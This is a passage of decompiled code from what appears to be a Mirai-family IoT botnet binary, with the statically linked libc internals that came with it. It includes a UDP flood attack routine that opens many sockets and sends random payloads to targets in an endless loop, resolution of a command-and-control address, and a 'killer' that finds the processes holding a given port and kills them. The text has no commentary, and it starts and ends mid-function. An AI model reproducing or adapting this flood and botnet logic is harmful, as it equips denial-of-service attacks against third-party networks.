  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar8 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar6 = attack_get_opt_int(param_3,param_4,0x1c,1);
  cVar2 = attack_get_opt_int(param_3,param_4,1);
  local_10.sa_family = 0;
  local_10.sa_data[0] = '\0';
  local_10.sa_data[1] = '\0';
  local_10.sa_data[2] = '\0';
  local_10.sa_data[3] = '\0';
  local_10.sa_data[4] = '\0';
  local_10.sa_data[5] = '\0';
  local_10.sa_data[6] = '\0';
  local_10.sa_data[7] = '\0';
  local_10.sa_data[8] = '\0';
  local_10.sa_data[9] = '\0';
  local_10.sa_data[10] = '\0';
  local_10.sa_data[0xb] = '\0';
  local_10.sa_data[0xc] = '\0';
  local_10.sa_data[0xd] = '\0';
  __buf = (void *)attack_get_opt_str(param_3,param_4,0x1d,0);
  bVar3 = attack_get_opt_int(param_3,param_4,0x1e,0);
  if (uVar5 == 0xffff) {
    uVar9 = rand_next();
    uVar9 = uVar9 % 0xfbff + 0x400;
    uVar5 = (ushort)(uVar9 >> 8) & 0xff | (ushort)((uVar9 & 0xff00ff) << 8);
  }
  else {
    uVar5 = uVar5 >> 8 | uVar5 << 8;
  }
  if (__buf == (void *)0x0) {
    if ((uVar8 & 0xffff) == 1 && uVar6 == 1) {
      uVar7 = uVar7 & 0xffff;
    }
    else {
      uVar10 = rand_next();
      uVar7 = (uint)uVar6 - (uVar8 & 0xffff);
      uVar9 = 0;
      if (uVar7 != 0) {
        uVar9 = uVar10 / uVar7;
      }
      uVar7 = (uVar8 & 0xffff) + (uVar10 - uVar9 * uVar7) & 0xffff;
    }
  }
  else {
    uVar7 = thunk_FUN_00400290(__buf);
    uVar7 = uVar7 & 0xffff;
  }
  for (lVar15 = 0; (int)lVar15 < (int)uVar1; lVar15 = lVar15 + 1) {
    pvVar16 = calloc(0xffff,1);
    *(void **)((long)pvVar12 + lVar15 * 8) = pvVar16;
    uVar6 = uVar4 >> 8 | uVar4 << 8;
    if (uVar4 == 0xffff) {
      uVar8 = rand_next();
      uVar8 = uVar8 % 0xd8ef + 10000;
      uVar6 = (ushort)(uVar8 >> 8) & 0xff | (ushort)((uVar8 & 0xff00ff) << 8);
    }
    *(ushort *)param_2->sa_data = uVar6;
    iVar11 = socket(2,2,0x11);
    *(int *)((long)pvVar13 + lVar15 * 4) = iVar11;
    if (iVar11 == -1) {
      return;
    }
    local_10.sa_data._0_2_ = uVar5;
    local_10.sa_family = 2;
    local_10.sa_data._2_4_ = 0;
    bind(iVar11,&local_10,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar8._0_2_ = param_2[1].sa_family;
      uVar8._2_1_ = param_2[1].sa_data[0];
      uVar8._3_1_ = param_2[1].sa_data[1];
      uVar8 = (uVar8 & 0xff00ff00) >> 8 | (uVar8 & 0xff00ff) << 8;
      uVar9 = rand_next();
      uVar8 = (uVar9 >> (ulong)((byte)param_2[1].sa_data[2] & 0x1f)) +
              (uVar8 >> 0x10 | uVar8 << 0x10);
      uVar8 = (uVar8 & 0xff00ff00) >> 8 | (uVar8 & 0xff00ff) << 8;
      *(uint *)(param_2->sa_data + 2) = uVar8 >> 0x10 | uVar8 << 0x10;
    }
    connect(iVar11,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  do {
    for (lVar15 = 0; (int)lVar15 < (int)uVar1; lVar15 = lVar15 + 1) {
      if (__buf == (void *)0x0) {
        pvVar16 = *(void **)((long)pvVar12 + lVar15 * 8);
        if (cVar2 != '\0') {
          rand_str(pvVar16,uVar7);
        }
        if (bVar3 == 0) {
          __n = (size_t)uVar7;
          goto LAB_004046d8;
        }
        for (iVar11 = 0; iVar11 < (int)(uint)bVar3; iVar11 = iVar11 + 1) {
          send(*(int *)((long)pvVar13 + lVar15 * 4),pvVar16,(ulong)uVar7,0x4000);
        }
      }
      else {
        uVar14 = thunk_FUN_00400290(__buf);
        uVar7 = (uint)uVar14 & 0xffff;
        if (bVar3 == 0) {
          __n = uVar14 & 0xffff;
          pvVar16 = __buf;
LAB_004046d8:
          send(*(int *)((long)pvVar13 + lVar15 * 4),pvVar16,__n,0x4000);
        }
        else {
          for (iVar11 = 0; iVar11 < (int)(uint)bVar3; iVar11 = iVar11 + 1) {
            send(*(int *)((long)pvVar13 + lVar15 * 4),__buf,uVar14 & 0xffff,0x4000);
          }
        }
      }
    }
  } while( true );
}

// ---- huawei_kill @ 00404750 ----

int huawei_kill(void)

{
  int iVar1;
  
  iVar1 = kill(huawei_scanner_pid,9);
  return iVar1;
}

// ---- teardown_connection @ 00404784 ----

uint teardown_connection(void)

{
  uint uVar1;
  
  if (fd_serv != -1) {
    close(fd_serv);
  }
  fd_serv = 0xffffffff;
  uVar1 = sleep(1);
  return uVar1;
}

// ---- resolve_cnc_addr @ 004047b0 ----

void resolve_cnc_addr(void)

{
  byte bVar1;
  uint uVar2;
  undefined *puVar3;
  int iVar4;
  uint uVar5;
  char *__cp;
  byte *pbVar6;
  long lVar7;
  in_addr local_8 [2];
  
  table_unlock_val(1);
  __cp = (char *)table_retrieve_val(1,0);
  iVar4 = inet_aton(__cp,local_8);
  puVar3 = PTR_srv_addr_0049fe48;
  if (iVar4 == 0) {
    pbVar6 = (byte *)resolv_lookup(__cp);
    table_lock_val(1);
    if (pbVar6 != (byte *)0x0) {
      lVar7 = *(long *)(pbVar6 + 8);
      uVar5 = rand_next();
      puVar3 = PTR_srv_addr_0049fe48;
      bVar1 = *pbVar6;
      uVar2 = 0;
      if (bVar1 != 0) {
        uVar2 = uVar5 / bVar1;
      }
      *(undefined4 *)(PTR_srv_addr_0049fe48 + 4) =
           *(undefined4 *)(lVar7 + (ulong)(uVar5 - uVar2 * bVar1) * 4);
      resolv_entries_free(pbVar6);
      *(undefined2 *)(puVar3 + 2) = 0x2be2;
    }
  }
  else {
    *(in_addr_t *)(PTR_srv_addr_0049fe48 + 4) = local_8[0].s_addr;
    *(undefined2 *)(puVar3 + 2) = 0x2be2;
    table_lock_val(1);
  }
  return;
}

// ---- nvr_scanner_kill @ 00404c00 ----

int nvr_scanner_kill(void)

{
  int iVar1;
  
  iVar1 = kill(nvr_scanner_pid,9);
  return iVar1;
}

// ---- killer_kill_by_port @ 0040537c ----

int killer_kill_by_port(uint param_1)

{
  byte *pbVar1;
  byte bVar2;
  bool bVar3;
  bool bVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  __pid_t __pid;
  long lVar8;
  long lVar9;
  char *pcVar10;
  DIR *__dirp;
  dirent64 *pdVar11;
  undefined8 uVar12;
  ssize_t sVar13;
  DIR *__dirp_00;
  int iVar14;
  long lVar15;
  undefined8 local_2228;
  undefined8 uStack_2220;
  undefined2 local_2218;
  undefined2 local_2216;
  undefined1 local_2214;
  byte local_2208 [520];
  char acStack_2000 [4096];
  char acStack_1000 [4096];
  
  thunk_FUN_00400290(acStack_2000,0,0x1000);
  thunk_FUN_00400290(acStack_1000,0,0x1000);
  thunk_FUN_00400290(local_2208,0,0x201);
  local_2228 = 0;
  uStack_2220 = 0;
  util_itoa((param_1 & 0xffff) >> 8 | (param_1 & 0xff) << 8,0x10,&local_2218);
  iVar5 = util_strlen(&local_2218);
  if (iVar5 == 2) {
    local_2216 = local_2218;
    local_2218 = 0x3030;
    local_2214 = 0;
  }
  table_unlock_val(0xc);
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  iVar5 = open("/proc/net/tcp",0);
  if (iVar5 != -1) {
    do {
      do {
        do {
          do {
            lVar8 = util_fdgets(local_2208,0x200,iVar5);
            if (lVar8 == 0) goto LAB_004054d8;
            lVar8 = 0;
            do {
              lVar15 = lVar8;
              bVar2 = local_2208[lVar15];
              lVar8 = lVar15 + 1;
            } while (bVar2 != 0x3a && bVar2 != 0);
          } while (bVar2 == 0);
          lVar15 = (long)((int)lVar15 + 2);
          lVar8 = lVar15;
          do {
            lVar9 = lVar8;
            lVar8 = lVar9 + 1;
          } while ((local_2208[lVar9] & 0xdf) != 0);
          pbVar1 = local_2208 + lVar15;
          local_2208[(int)lVar9] = 0;
          uVar6 = util_strlen(pbVar1);
          iVar7 = util_stristr(pbVar1,uVar6,&local_2218);
        } while (iVar7 == -1);
        bVar4 = false;
        bVar3 = false;
        iVar7 = 0;
        lVar8 = (long)((int)lVar9 + 2);
        while( true ) {
          bVar2 = local_2208[lVar8];
          iVar14 = (int)lVar8;
          if (bVar2 == 0) break;
          lVar8 = lVar8 + 1;
          if (bVar2 == 0x20 || bVar2 == 9) {
            bVar3 = true;
          }
          else if (bVar3) {
            iVar7 = iVar7 + 1;
            if (iVar7 == 1) {
              if (local_2208[iVar14 + 1] == 0x41) {
                bVar4 = true;
              }
            }
            else if (iVar7 == 7) break;
            bVar3 = false;
          }
        }
      } while (!bVar4);
      lVar8 = (long)iVar14;
      do {
        lVar15 = lVar8;
        lVar8 = lVar15 + 1;
      } while ((local_2208[lVar15] & 0xdf) != 0);
      pbVar1 = local_2208 + iVar14;
      local_2208[(int)lVar15] = 0;
      iVar7 = util_strlen(pbVar1);
    } while (0xf < iVar7);
    util_strcpy(&local_2228,pbVar1);
LAB_004054d8:
    close(iVar5);
    iVar5 = util_strlen(&local_2228);
    if (iVar5 != 0) {
      iVar5 = 0;
      pcVar10 = (char *)table_retrieve_val(0xc,0);
      __dirp = opendir(pcVar10);
      if (__dirp != (DIR *)0x0) {
        while ((pdVar11 = readdir64(__dirp), pdVar11 != (dirent64 *)0x0 && (iVar5 == 0))) {
          if ((byte)(pdVar11->d_name[0] - 0x30U) < 10) {
            pcVar10 = pdVar11->d_name;
            uVar12 = table_retrieve_val(0xc,0);
            util_strcpy(acStack_2000,uVar12);
            iVar7 = util_strlen(acStack_2000);
            util_strcpy(acStack_2000 + iVar7,pcVar10);
            iVar7 = util_strlen(acStack_2000);
            uVar12 = table_retrieve_val(0xd,0);
            util_strcpy(acStack_2000 + iVar7,uVar12);
            sVar13 = readlink(acStack_2000,acStack_1000,0x1000);
            if (sVar13 != -1) {
              uVar12 = table_retrieve_val(0xc,0);
              util_strcpy(acStack_2000,uVar12);
              iVar7 = util_strlen(acStack_2000);
              util_strcpy(acStack_2000 + iVar7,pcVar10);
              iVar7 = util_strlen(acStack_2000);
              uVar12 = table_retrieve_val(0xe,0);
              util_strcpy(acStack_2000 + iVar7,uVar12);
              __dirp_00 = opendir(acStack_2000);
              if (__dirp_00 != (DIR *)0x0) {
                while ((pdVar11 = readdir64(__dirp_00), pdVar11 != (dirent64 *)0x0 && (iVar5 == 0)))
                {
                  util_zero(acStack_1000,0x1000);
                  uVar12 = table_retrieve_val(0xc,0);
                  util_strcpy(acStack_2000,uVar12);
                  iVar7 = util_strlen(acStack_2000);
                  util_strcpy(acStack_2000 + iVar7,pcVar10);
                  iVar7 = util_strlen(acStack_2000);
                  uVar12 = table_retrieve_val(0xe,0);
                  util_strcpy(acStack_2000 + iVar7,uVar12);
                  iVar7 = util_strlen(acStack_2000);
                  util_strcpy(acStack_2000 + iVar7,&DAT_00463050);
                  iVar7 = util_strlen(acStack_2000);
                  util_strcpy(acStack_2000 + iVar7,pdVar11->d_name);
                  sVar13 = readlink(acStack_2000,acStack_1000,0x1000);
                  if (sVar13 != -1) {
                    uVar6 = util_strlen(acStack_1000);
                    iVar7 = util_stristr(acStack_1000,uVar6,&local_2228);
                    if (iVar7 != -1) {
                      __pid = util_atoi(pcVar10,10);
                      iVar5 = 1;
                      kill(__pid,9);
                    }
                  }
                }
                closedir(__dirp_00);
              }
            }
          }
        }
        closedir(__dirp);
      }
      sleep(1);
      table_lock_val(0xc);
      table_lock_val(0xd);
      table_lock_val(0xe);
      return iVar5;
    }
    table_lock_val(0xc);
    table_lock_val(0xd);
    table_lock_val(0xe);
  }
  return 0;
}

// ---- kill @ 00406a40 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  
  CallSupervisor(0);
  if ((ulong)(uint)__pid < 0xfffffffffffff001) {
    return __pid;
  }
  iVar1 = __syscall_error(0x81,(ulong)(uint)__pid,__sig);
  return iVar1;
}

// ---- __abort_fork_reset_child @ 00406b00 ----

int __abort_fork_reset_child(void)

{
  int iVar1;
  
  iVar1 = pthread_rwlock_init((pthread_rwlock_t *)&lock,(pthread_rwlockattr_t *)0x0);
  return iVar1;
}

// ---- __isoc23_strtoll @ 004078c0 ----

void __isoc23_strtoll(void)

{
  undefined8 uVar1;
  
  uVar1 = tpidr_el0;
  ____strtoll_l_internal();
  return;
}

// ---- __isoc23_strtol_l @ 00407e40 ----

void __isoc23_strtol_l(void)

{
  ____strtoll_l_internal();
  return;
}

// ---- __pthread_kill_implementation.constprop.0 @ 004088c0 ----

int __pthread_kill_implementation_constprop_0(long param_1)

{
  long lVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  long lVar5;
  undefined8 uVar6;
  
  lVar1 = tpidr_el0;
  lVar5 = *(long *)PTR___stack_chk_guard_0049fb78;
  if (param_1 == lVar1 + -0x720) {
    CallSupervisor(0);
    uVar4 = getpid();
    uVar6 = 0x83;
    CallSupervisor(0);
    iVar2 = 0;
    if (0xfffff000 < uVar4) {
      iVar2 = -uVar4;
    }
    goto LAB_00408978;
  }
  CallSupervisor(0);
  lVar1 = param_1 + 0x704;
  iVar2 = __aarch64_cas4_acq(0x87,0,1,lVar1,8);
  if (iVar2 != 0) {
    __lll_lock_wait_private(lVar1);
  }
  if ((*(byte *)(param_1 + 0x701) & 1) == 0) {
    uVar4 = getpid();
    CallSupervisor(0);
    if (uVar4 < 0xfffff001) goto LAB_00408944;
    iVar2 = -uVar4;
  }
  else {
LAB_00408944:
    iVar2 = 0;
  }
  iVar3 = __aarch64_swp4_rel(0,lVar1);
  if (1 < iVar3) {
    __lll_lock_wake_private(lVar1);
  }
  uVar6 = 0x87;
  CallSupervisor(0);
LAB_00408978:
  if (lVar5 - *(long *)PTR___stack_chk_guard_0049fb78 != 0) {
    __stack_chk_fail(uVar6,PTR___stack_chk_guard_0049fb78,0,
                     lVar5 - *(long *)PTR___stack_chk_guard_0049fb78);
  }
  return iVar2;
}

// ---- __pthread_kill_internal @ 00408a80 ----

void __pthread_kill_internal(void)

{
  __pthread_kill_implementation_constprop_0();
  return;
}

// ---- pthread_kill @ 00408a88 ----

int pthread_kill(pthread_t __threadid,int __signo)

{
  int iVar1;
  
  if (1 < __signo - 0x20U) {
    iVar1 = __pthread_kill_implementation_constprop_0();
    return iVar1;
  }
  return 0x16;
}

// ---- _int_free_maybe_consolidate.part.0 @ 0040b2b0 ----

void _int_free_maybe_consolidate_part_0(undefined4 *param_1)

{
  long lVar1;
  ulong uVar2;
  undefined8 *puVar3;
  long lVar4;
  void *pvVar5;
  long lVar6;
  ulong uVar7;
  undefined8 *__addr;
  undefined8 *puVar8;
  long lVar9;
  long lVar10;
  uint uVar11;
  ulong uVar12;
  undefined4 *puVar13;
  undefined8 *puVar14;
  char local_69;
  long local_68;
  
  local_68 = *(long *)PTR___stack_chk_guard_0049fb78;
  if (param_1[2] == 0) {
    if (param_1 != &main_arena) goto LAB_0040b2f8;
LAB_0040b530:
    if (mp_ <= (*(ulong *)(*(long *)(param_1 + 0x18) + 8) & 0xfffffffffffffff8)) {
      lVar10 = local_68 - *(long *)PTR___stack_chk_guard_0049fb78;
      if (lVar10 == 0) {
        systrim_constprop_0(DAT_004a0150,0,0);
        return;
      }
      goto LAB_0040b748;
    }
  }
  else {
    malloc_consolidate();
    if (param_1 == &main_arena) goto LAB_0040b530;
LAB_0040b2f8:
    uVar2 = DAT_004a0150;
    puVar3 = *(undefined8 **)(param_1 + 0x18);
    if (DAT_004a0178 == 0) {
      __addr = (undefined8 *)((ulong)puVar3 & 0xfffffffffc000000);
      puVar13 = (undefined4 *)*__addr;
      if (param_1 != puVar13) goto LAB_0040b728;
      uVar12 = 0x4000000;
    }
    else {
      uVar12 = DAT_004a0178 << 2;
      __addr = (undefined8 *)(DAT_004a0178 * -4 & (ulong)puVar3);
      puVar13 = (undefined4 *)*__addr;
      if (param_1 != puVar13) {
LAB_0040b728:
        __libc_assert_fail("heap->ar_ptr == av","malloc.c",0x12f3,"_int_free_maybe_consolidate");
      }
    }
    if (puVar3 == __addr + 6) {
      lVar10 = DAT_004a0150 + 0x20;
      do {
        lVar4 = aligned_heap_area;
        puVar8 = (undefined8 *)__addr[1];
        lVar6 = puVar8[2] + -0x10;
        uVar7 = (long)puVar8 + lVar6 & 0xf;
        lVar6 = lVar6 - uVar7;
        if (*(long *)((long)puVar8 + lVar6 + 8) != 1) {
          __libc_assert_fail("chunksize_nomask (p) == (0 | PREV_INUSE)","arena.c",0x229,"heap_trim")
          ;
        }
        puVar14 = (undefined8 *)((long)puVar8 + (lVar6 - *(long *)((long)puVar8 + lVar6)));
        lVar9 = -*(long *)((long)puVar8 + lVar6);
        lVar1 = (puVar14[1] & 0xfffffffffffffff8) + uVar7;
        uVar7 = lVar1 + 0x10;
        if (0x3e < lVar1 + 0xfU) {
          __libc_assert_fail("new_size > 0 && new_size < (long) (2 * MINSIZE)","arena.c",0x22c,
                             "heap_trim");
        }
        if ((puVar14[1] & 1) == 0) {
          uVar7 = uVar7 + *(long *)((long)puVar8 + lVar9 + lVar6);
        }
        if ((long)uVar7 < 1 || uVar12 <= uVar7) {
          __libc_assert_fail("new_size > 0 && new_size < max_size","arena.c",0x22f,"heap_trim");
        }
        if ((uVar12 - puVar8[2]) + uVar7 < (ulong)(lVar10 + __addr[4])) {
          uVar7 = puVar3[1];
          break;
        }
        *(long *)(puVar13 + 0x222) = *(long *)(puVar13 + 0x222) - __addr[2];
        if (lVar4 == (long)__addr + uVar12) {
          aligned_heap_area = 0;
        }
        munmap(__addr,uVar12);
        if ((puVar14[1] & 1) == 0) {
          puVar14 = (undefined8 *)((long)puVar14 - *(long *)((long)puVar8 + lVar9 + lVar6));
          unlink_chunk_isra_0(puVar14);
        }
        if (((long)puVar14 + uVar7 & puVar8[4] - 1) != 0) {
          __libc_assert_fail("((unsigned long) ((char *) p + new_size) & (heap->pagesize - 1)) == 0"
                             ,"arena.c",0x23e,"heap_trim");
        }
        if ((long)puVar14 + uVar7 != (long)puVar8 + puVar8[2]) {
          __libc_assert_fail("((char *) p + new_size) == ((char *) heap + heap->size)","arena.c",
                             0x240,"heap_trim");
        }
        *(undefined8 **)(puVar13 + 0x18) = puVar14;
        uVar7 = uVar7 | 1;
        puVar14[1] = uVar7;
        __addr = puVar8;
        puVar3 = puVar14;
      } while (puVar14 == puVar8 + 6);
    }
    else {
      uVar7 = puVar3[1];
    }
    uVar7 = uVar7 & 0xfffffffffffffff8;
    if ((((mp_ <= uVar7) && (uVar12 = uVar7 - 0x21, -1 < (long)uVar12 && uVar2 < uVar12)) &&
        (uVar2 = -__addr[4] & uVar12 - uVar2, uVar2 != 0)) &&
       (lVar10 = __addr[2] - uVar2, 0x2f < lVar10)) {
      if ((int)may_shrink_heap_12 < 0) {
        uVar11 = *(uint *)PTR___libc_enable_secure_0049fcd0;
        may_shrink_heap_12 = uVar11;
        if (uVar11 == 0) {
          uVar12 = __open64_nocancel("/proc/sys/vm/overcommit_memory",0x80000);
          if (-1 < (int)uVar12) {
            lVar4 = __read_nocancel(uVar12,&local_69,1);
            if (0 < lVar4) {
              uVar11 = (uint)(local_69 == '2');
            }
            may_shrink_heap_12 = uVar11;
            __close_nocancel(uVar12 & 0xffffffff);
          }
          if (may_shrink_heap_12 == 0) goto LAB_0040b5a4;
        }
LAB_0040b618:
        pvVar5 = mmap64((void *)((long)__addr + lVar10),uVar2,0,0x32,-1,0);
        if (pvVar5 == (void *)0xffffffffffffffff) goto LAB_0040b4ec;
        __addr[3] = lVar10;
      }
      else {
        if (may_shrink_heap_12 != 0) goto LAB_0040b618;
LAB_0040b5a4:
        madvise((void *)((long)__addr + lVar10),uVar2,4);
      }
      lVar4 = *(long *)(puVar13 + 0x222);
      __addr[2] = lVar10;
      *(ulong *)(puVar13 + 0x222) = lVar4 - uVar2;
      puVar3[1] = uVar7 - uVar2 | 1;
    }
  }
LAB_0040b4ec:
  lVar10 = local_68 - *(long *)PTR___stack_chk_guard_0049fb78;
  if (lVar10 == 0) {
    return;
  }
LAB_0040b748:
  __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,lVar10);
}

// ---- __malloc_fork_lock_parent @ 0040dd0c ----

void __malloc_fork_lock_parent(void)

{
  int iVar1;
  undefined4 *puVar2;
  
  if ((__malloc_initialized & 1) != 0) {
    iVar1 = __aarch64_cas4_acq(0,1,&list_lock);
    if (iVar1 != 0) {
      __lll_lock_wait_private(&list_lock);
    }
    puVar2 = &main_arena;
    do {
      iVar1 = __aarch64_cas4_acq(0,1,puVar2);
      if (iVar1 != 0) {
        __lll_lock_wait_private(puVar2);
      }
      puVar2 = *(undefined4 **)(puVar2 + 0x21c);
    } while (puVar2 != &main_arena);
    return;
  }
  return;
}

// ---- __malloc_fork_unlock_parent @ 0040ddac ----

void __malloc_fork_unlock_parent(void)

{
  int iVar1;
  undefined4 *puVar2;
  
  if ((__malloc_initialized & 1) != 0) {
    puVar2 = &main_arena;
    do {
      iVar1 = __aarch64_swp4_rel(0,puVar2);
      if (1 < iVar1) {
        __lll_lock_wake_private(puVar2);
      }
      puVar2 = *(undefined4 **)(puVar2 + 0x21c);
    } while (puVar2 != &main_arena);
    iVar1 = __aarch64_swp4_rel(0,&list_lock);
    if (1 < iVar1) {
      __lll_lock_wake_private(&list_lock);
      return;
    }
  }
  return;
}

// ---- __malloc_fork_unlock_child @ 0040de60 ----

void __malloc_fork_unlock_child(void)

{
  long lVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  
  if ((__malloc_initialized & 1) != 0) {
    lVar1 = tpidr_el0;
    free_list_lock = 0;
    puVar4 = *(undefined4 **)(lVar1 + 0x50);
    if (puVar4 != (undefined4 *)0x0) {
      *(undefined8 *)(puVar4 + 0x220) = 1;
    }
    puVar3 = &main_arena;
    free_list = (undefined4 *)0x0;
    do {
      *puVar3 = 0;
      if (puVar4 != puVar3) {
        puVar2 = puVar3;
        *(undefined4 **)(puVar3 + 0x21e) = free_list;
        free_list = puVar2;
        *(undefined8 *)(puVar3 + 0x220) = 0;
      }
      puVar3 = *(undefined4 **)(puVar3 + 0x21c);
    } while (puVar3 != &main_arena);
    list_lock = 0;
  }
  return;
}

// ---- fork @ 00413040 ----
__pid_t fork(void)

{
  byte bVar1;
  undefined *puVar2;
  undefined *puVar3;
  char cVar4;
  bool bVar5;
  bool bVar6;
  int iVar7;
  undefined8 uVar8;
  undefined *puVar9;
  long lVar10;
  uint *puVar11;
  long *plVar12;
  long lVar13;
  long *plVar14;
  ulong uVar15;
  long *plVar16;
  undefined8 *puVar17;
  long *plVar18;
  undefined4 uVar19;
  long *plVar20;
  undefined auStack_128 [192];
  long local_68;
  
  cVar4 = __libc_single_threaded;
  bVar5 = __libc_single_threaded == '\0';
  local_68 = *(long *)PTR___stack_chk_guard_0049fb78;
  uVar8 = __run_prefork_handlers(bVar5,0);
  if (cVar4 == '\0') {
    puVar9 = PTR_0049fdd8;
    if (PTR_0049fdd8 != (undefined *)0x0) {
      puVar9 = auStack_128;
    }
    _IO_proc_file_chain_lock(puVar9);
    _IO_list_lock();
    if (PTR___malloc_fork_lock_parent_0049fd48 == (undefined *)0x0) {
      iVar7 = _Fork();
    }
    else {
      __malloc_fork_lock_parent();
      iVar7 = _Fork();
    }
    if (iVar7 != 0) {
      lVar10 = tpidr_el0;
      uVar19 = *(undefined4 *)(lVar10 + 0x28);
      if (PTR___malloc_fork_unlock_parent_0049ff68 != (undefined *)0x0) {
        __malloc_fork_unlock_parent();
      }
      _IO_list_unlock();
      _IO_proc_file_chain_unlock();
      goto LAB_00413354;
    }
    __fork_generation = __fork_generation + 4;
    __default_pthread_attr_lock = 0;
    __nptl_nthreads = 1;
    *(undefined4 *)PTR__dl_stack_cache_lock_0049fbd8 = 0;
    if (PTR___getrandom_fork_subprocess_0049fc08 != (undefined *)0x0) {
      __getrandom_fork_subprocess();
    }
    if (PTR___abort_fork_reset_child_0049fe80 != (undefined *)0x0) {
      __abort_fork_reset_child();
    }
    if (PTR___malloc_fork_unlock_child_0049fdb8 != (undefined *)0x0) {
      __malloc_fork_unlock_child();
    }
    for (lVar10 = _IO_iter_begin(); lVar13 = _IO_iter_end(), lVar10 != lVar13;
        lVar10 = _IO_iter_next(lVar10)) {
      puVar11 = (uint *)_IO_iter_file(lVar10);
      if ((*puVar11 >> 0xf & 1) == 0) {
        lVar13 = _IO_iter_file(lVar10);
        puVar17 = *(undefined8 **)(lVar13 + 0x88);
        *puVar17 = 0;
        puVar17[1] = 0;
      }
    }
    _IO_list_resetlock();
    _IO_proc_file_chain_resetlock();
  }
  else {
    iVar7 = _Fork();
    if (iVar7 != 0) {
      lVar10 = tpidr_el0;
      uVar19 = *(undefined4 *)(lVar10 + 0x28);
LAB_00413354:
      __run_postfork_handlers(2,bVar5,uVar8);
      if (iVar7 < 0) {
        *(undefined4 *)(lVar10 + 0x28) = uVar19;
      }
      goto LAB_0041336c;
    }
    __fork_generation = __fork_generation + 4;
  }
  puVar3 = PTR__dl_load_lock_0049fef0;
  puVar2 = PTR__dl_in_flight_stack_0049fe40;
  puVar9 = PTR__dl_load_tls_lock_0049fbe0;
  lVar10 = tpidr_el0;
  uVar15 = *(ulong *)PTR__dl_in_flight_stack_0049fe40;
  *(undefined8 *)(PTR__dl_load_lock_0049fef0 + 0x10) = 0;
  *(undefined8 *)(puVar3 + 0x18) = 0;
  *(undefined8 *)(puVar9 + 0x10) = 0;
  *(undefined8 *)(puVar9 + 0x18) = 0;
  *(undefined8 *)puVar3 = 0;
  *(undefined8 *)(puVar3 + 8) = 0;
  *(undefined8 *)puVar9 = 0;
  *(undefined8 *)(puVar9 + 8) = 0;
  *(undefined4 *)(puVar9 + 0x10) = 1;
  *(undefined4 *)(puVar3 + 0x10) = 1;
  *(undefined8 *)(puVar3 + 0x20) = 0;
  *(undefined8 *)(puVar3 + 0x28) = 0;
  *(undefined8 *)(puVar9 + 0x20) = 0;
  *(undefined8 *)(puVar9 + 0x28) = 0;
  plVar18 = (long *)PTR__dl_stack_used_0049fef8;
  if (uVar15 == 0) {
    plVar20 = *(long **)PTR__dl_stack_used_0049fef8;
  }
  else {
    plVar12 = (long *)(uVar15 & 0xfffffffffffffffe);
    if ((uVar15 & 1) == 0) {
      lVar13 = *plVar12;
      plVar12 = (long *)plVar12[1];
      *(long **)(lVar13 + 8) = plVar12;
      plVar18 = (long *)PTR__dl_stack_used_0049fef8;
      *plVar12 = lVar13;
      *(undefined8 *)puVar2 = 0;
      plVar20 = (long *)*plVar18;
    }
    else {
      plVar20 = *(long **)PTR__dl_stack_used_0049fef8;
      plVar14 = (long *)plVar20[1];
      puVar17 = (undefined8 *)PTR__dl_stack_used_0049fef8;
      plVar16 = plVar20;
      if (plVar14 == (long *)PTR__dl_stack_used_0049fef8) {
        plVar16 = *(long **)PTR__dl_stack_cache_0049fc48;
        plVar14 = (long *)plVar16[1];
        puVar17 = (undefined8 *)PTR__dl_stack_cache_0049fc48;
        if (plVar14 != (long *)PTR__dl_stack_cache_0049fc48) goto LAB_0041344c;
      }
      else {
LAB_0041344c:
        if (plVar12 != plVar14) {
          __libc_assert_fail("l->next->prev == elem","../sysdeps/nptl/fork.h",0x55,"reclaim_stacks")
          ;
        }
        *plVar12 = (long)plVar16;
        plVar12[1] = (long)puVar17;
        *puVar17 = plVar12;
        plVar20 = (long *)*plVar18;
      }
      *(undefined8 *)puVar2 = 0;
    }
  }
  puVar2 = PTR__dl_stack_cache_actsize_0049fdf0;
  puVar9 = PTR___getrandom_reset_state_0049fc98;
  if (plVar20 == plVar18) {
    puVar17 = *(undefined8 **)PTR__dl_stack_user_0049fb90;
    plVar12 = (long *)PTR__dl_stack_user_0049fb90;
    if (puVar17 != (undefined8 *)PTR__dl_stack_user_0049fb90) goto LAB_00413180;
  }
  else {
    do {
      if ((long *)(lVar10 + -0x720) != plVar20 + -0x18) {
        lVar13 = *(long *)puVar2;
        *(undefined4 *)(plVar20 + 2) = 0;
        bVar1 = *(byte *)(plVar20 + 0x6a);
        *(long *)puVar2 = plVar20[0x7b] + lVar13;
        if ((bVar1 & 1) != 0) {
          plVar12 = plVar20 + 0x4b;
          thunk_FUN_00400290(plVar20 + 10,0,0x200);
          *(undefined1 *)(plVar20 + 0x6a) = 0;
          do {
            if (*plVar12 != 0) {
              thunk_FUN_00400290(*plVar12,0,0x200);
              *(undefined1 *)(plVar20 + 0x6a) = 1;
            }
            plVar12 = plVar12 + 1;
          } while (plVar20 + 0x6a != plVar12);
        }
        if (puVar9 != (undefined *)0x0) {
          __getrandom_reset_state(plVar20 + -0x18);
        }
      }
      plVar20 = (long *)*plVar20;
    } while (plVar20 != plVar18);
    puVar17 = *(undefined8 **)PTR__dl_stack_user_0049fb90;
    plVar12 = (long *)PTR__dl_stack_user_0049fb90;
    if (puVar17 != (undefined8 *)PTR__dl_stack_user_0049fb90) {
LAB_00413180:
      plVar12 = (long *)PTR__dl_stack_user_0049fb90;
      bVar6 = PTR___getrandom_reset_state_0049fc98 != (undefined *)0x0;
      do {
        if (bVar6 && (long *)(lVar10 + -0x720) != puVar17 + -0x18) {
          __getrandom_reset_state();
        }
        puVar17 = (undefined8 *)*puVar17;
      } while (puVar17 != plVar12);
    }
    puVar9 = PTR__dl_stack_cache_0049fc48;
    if ((long *)*plVar18 != plVar18) {
      ((long *)*plVar18)[1] = (long)PTR__dl_stack_cache_0049fc48;
      plVar20 = (long *)plVar18[1];
      lVar13 = *(long *)puVar9;
